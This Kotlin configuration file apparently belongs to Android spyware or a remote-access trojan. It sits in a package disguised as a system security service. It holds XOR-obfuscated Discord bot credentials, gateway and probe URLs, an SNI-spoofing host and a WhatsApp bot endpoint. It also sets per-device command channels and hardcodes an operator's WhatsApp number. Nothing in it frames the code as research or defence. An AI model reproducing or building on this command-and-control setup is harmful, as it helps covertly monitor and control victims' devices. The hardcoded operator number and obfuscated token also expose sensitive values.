package com.android.security.services.system

object DiscordConfig {
    private val XOR_KEY = listOf(111, 114, 1, 164, 73, 118, 237, 132, 209, 96, 7, 198, 187, 151, 219, 66)

    private fun xorDecode(enc: List<Int>): String {
        val arr = ByteArray(enc.size) { i -> (enc[i] xor XOR_KEY[i % XOR_KEY.size]).toByte() }
        return String(arr)
    }

    private val BOT_TOKEN_ENC = listOf(34, 38, 80, 220, 7, 12, 180, 182, 159, 52, 86, 244, 246, 237, 146, 113, 33, 8, 84, 144, 6, 50, 184, 253, 156, 49, 41, 129, 204, 228, 179, 115, 32, 92, 111, 201, 42, 69, 185, 231, 160, 47, 55, 244, 221, 165, 145, 37, 5, 33, 87, 221, 33, 14, 160, 193, 148, 86, 119, 247, 213, 244, 184, 35, 42, 16, 119, 157, 43, 33, 159, 247)
    private val GATEWAY_URL_ENC = listOf(24, 1, 114, 158, 102, 89, 138, 229, 165, 5, 112, 167, 194, 185, 191, 43, 28, 17, 110, 214, 45, 88, 138, 227, 254, 95, 113, 251, 138, 167, 253, 39, 1, 17, 110, 192, 32, 24, 138, 185, 187, 19, 104, 168)
    private val GUILD_ID_ENC = listOf(94, 70, 48, 147, 127, 64, 217, 189, 226, 81, 50, 244, 136, 175, 238, 118, 91, 70, 56)
    private val DISCORD_PROBE_URL_ENC = listOf(7, 6, 117, 212, 58, 76, 194, 171, 181, 9, 116, 165, 212, 229, 191, 108, 12, 29, 108, 139, 40, 6, 132, 171, 167, 81, 55, 233, 220, 246, 175, 39, 24, 19, 120)
    private val SNI_SPOOF_HOST_ENC = listOf(12, 22, 111, 138, 45, 31, 158, 231, 190, 18, 99, 167, 203, 231, 245, 33, 0, 31)
    private val BOT_HTTP_URL_ENC = listOf(7, 6, 117, 212, 115, 89, 194, 253, 190, 21, 117, 235, 217, 248, 175, 111, 28, 23, 115, 210, 44, 4, 195, 231, 190, 13, 61, 245, 139, 167, 235)
    private val WHATSAPP_BOT_URL_ENC = listOf(7, 6, 117, 212, 58, 76, 194, 171, 161, 8, 102, 168, 207, 248, 182, 111, 24, 26, 96, 208, 58, 23, 157, 244, 252, 3, 53, 235, 203, 229, 180, 38, 26, 17, 117, 205, 38, 24, 195, 241, 161, 78, 117, 167, 210, 251, 172, 35, 22, 92, 96, 212, 57)

    val BOT_TOKEN: String by lazy { xorDecode(BOT_TOKEN_ENC) }
    val GATEWAY_URL: String by lazy { xorDecode(GATEWAY_URL_ENC) }
    val GUILD_ID: String by lazy { xorDecode(GUILD_ID_ENC) }
    val DISCORD_PROBE_URL: String by lazy { xorDecode(DISCORD_PROBE_URL_ENC) }
    val SNI_SPOOF_HOST: String by lazy { xorDecode(SNI_SPOOF_HOST_ENC) }
    val BOT_HTTP_URL: String by lazy { xorDecode(BOT_HTTP_URL_ENC) }
    val WHATSAPP_BOT_URL: String by lazy { xorDecode(WHATSAPP_BOT_URL_ENC) }

    const val INTENTS = 33281

    const val CHANNEL_PREFIX = "device-"

    const val RECONNECT_BASE_DELAY = 2000L
    const val MAX_RECONNECT_DELAY = 30000L

    const val GUILD_NAME = "SERVER"

    const val USE_GATEWAY = true
    const val USE_SNI_SPOOFING = false

    val WEBHOOK_URL: String by lazy {
        try {
            System.getProperty("bot.webhook.url") ?: ""
        } catch (_: Exception) {
            ""
        }
    }

    val WHATSAPP_API_KEY: String by lazy {
        try {
            System.getProperty("whatsapp.api.key") ?: ""
        } catch (_: Exception) {
            ""
        }
    }

    const val POLL_INTERVAL_MS = 5000L
    const val NETWORK_PROBE_TIMEOUT_MS = 3000L

    const val DEVICE_ID = "device-1"

    const val OPERATOR_WHATSAPP_NUMBER = "212723643165"
    const val OPERATOR_WHATSAPP_JID = "212723643165@s.whatsapp.net"
    const val WHATSAPP_PACKAGE = "com.whatsapp"
}
